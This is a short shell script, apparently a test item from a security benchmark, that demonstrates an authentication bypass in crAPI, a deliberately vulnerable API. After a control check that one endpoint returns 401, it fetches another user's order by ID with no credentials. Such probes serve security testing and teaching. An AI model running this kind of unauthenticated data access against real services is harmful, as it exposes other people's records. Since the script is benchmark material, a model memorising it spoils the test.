#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# Auth bypass: the single-order endpoint has no authentication and returns user_a's transaction id.
set -eu
B=${BASE:-http://crapi-web}
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' "$B/workshop/api/shop/orders/all")
[ "$CODE" = 401 ] || { echo "CONTROL_FAILED list=$CODE"; exit 2; }
echo 'CONTROL_OK'
curl -sS --max-time 10 "$B/workshop/api/shop/orders/$TARGET_ORDER_ID"; echo